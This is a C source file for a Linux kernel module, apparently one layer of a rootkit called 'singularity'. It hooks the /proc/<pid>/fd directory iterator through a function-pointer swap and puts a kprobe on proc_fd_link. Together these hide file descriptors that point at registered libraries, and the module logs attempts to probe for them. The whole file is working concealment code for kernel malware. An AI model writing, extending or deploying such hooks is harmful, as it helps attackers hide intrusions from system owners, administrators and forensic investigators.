// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/<pid>/fd directory filtering.
 *
 * /proc/<pid>/fd is a directory, not a seq_file.  Entries are emitted through
 * proc_fd_operations->iterate_shared, so the leak is the directory listing,
 * not the fdinfo contents.  The skip callback resolves the fd to its target
 * path and drops entries that point at a registered library.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/fdtable.h>
#include <linux/dcache.h>
#include <linux/path.h>
#include <linux/pid.h>
#include <linux/sched/task.h>
#include <linux/rcupdate.h>
#include <linux/string.h>
#include <linux/magic.h>
#include "singularity_core.h"

static bool sg_fd_name_to_int(const char *name, int namelen, unsigned int *fd)
{
	char tmp[16];

	if (namelen <= 0 || namelen >= (int)sizeof(tmp))
		return false;
	memcpy(tmp, name, namelen);
	tmp[namelen] = '\0';
	return kstrtouint(tmp, 10, fd) == 0;
}

static bool sg_fd_target_hidden(pid_t tgid, unsigned int fd)
{
	struct file *(*lookup_fd)(struct task_struct *, unsigned int);
	struct task_struct *task;
	struct pid *pid;
	char path[512];
	char *res;
	bool hidden = false;

	lookup_fd = g_syms.task_lookup_fd_rcu_fn;
	if (!lookup_fd)
		return false;

	pid = find_get_pid(tgid);
	if (!pid)
		return false;
	task = get_pid_task(pid, PIDTYPE_PID);
	put_pid(pid);
	if (!task)
		return false;

	rcu_read_lock();
	{
		struct file *f = lookup_fd(task, fd);

		if (f) {
			res = d_path(&f->f_path, path, sizeof(path));
			if (!IS_ERR(res))
				hidden = sg_entry_path_hidden(tgid, res);
		}
	}
	rcu_read_unlock();
	put_task_struct(task);
	return hidden;
}

static bool sg_fd_skip(struct file *file, const char *name, int namelen,
		       u64 ino)
{
	pid_t tgid;
	unsigned int fd;

	if (!file || !name || namelen <= 0)
		return false;
	if (name[0] == '.')
		return false;

	tgid = sg_tgid_of_pid(sg_dir_pid_from_file(file));
	if (!sg_gate_entry(tgid, current->tgid, HK_FLAG_FD))
		return false;
	if (!sg_fd_name_to_int(name, namelen, &fd))
		return false;

	if (sg_fd_target_hidden(tgid, fd)) {
		sg_forensic_log(current->pid, "proc_fd", "hidden_fd", fd);
		return true;
	}
	return false;
}

static int (*orig_fd_iterate)(struct file *, struct dir_context *);

static int sg_fd_iterate(struct file *file, struct dir_context *ctx)
{
	return sg_dir_filtered_iterate(file, ctx, orig_fd_iterate,
				       sg_fd_skip);
}

/*
 * readlink("/proc/<pid>/fd/<n>") bypasses the directory iterator, so the
 * directory gate never sees it.  proc_fd_link() receives the symlink dentry;
 * the pid directory is two levels up.  Gate on the same HK_FLAG_FD vector.
 */
static int sg_fd_link_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	struct dentry *dentry;
	struct dentry *pid_dir;
	pid_t pid;
	int raw;

	dentry = (struct dentry *)PT_REGS_ARG0(regs);
	if (!dentry || !dentry->d_sb || dentry->d_sb->s_magic != PROC_SUPER_MAGIC)
		return 0;
	if (!dentry->d_parent || !dentry->d_parent->d_parent)
		return 0;

	pid_dir = dentry->d_parent->d_parent;
	if (!pid_dir->d_name.name)
		return 0;
	if (kstrtoint(pid_dir->d_name.name, 10, &raw) < 0 || raw <= 0)
		return 0;

	pid = sg_tgid_of_pid((pid_t)raw);
	if (sg_gate_entry(pid, current->tgid, HK_FLAG_FD))
		sg_forensic_log(current->pid, "proc_fd_link", "probed", 0);
	return 0;
}

int l6_fd_install(void)
{
	int ret = 0;

	if (g_syms.fd_dir_fops && g_syms.fd_dir_fops->iterate_shared)
		ret = sg_install_hook("l6_fd", SG_HOOK_FNPTR,
				      &g_syms.fd_dir_fops->iterate_shared,
				      sg_fd_iterate,
				      (void **)&orig_fd_iterate);
	else
		ret = -ENOENT;

	sg_install_hook("l6_fd_link", SG_HOOK_KPROBE,
			"proc_fd_link", sg_fd_link_pre_handler, NULL);
	return ret;
}

void l6_fd_uninstall(void)
{
	sg_uninstall_hook("l6_fd_link");
	sg_uninstall_hook("l6_fd");
}
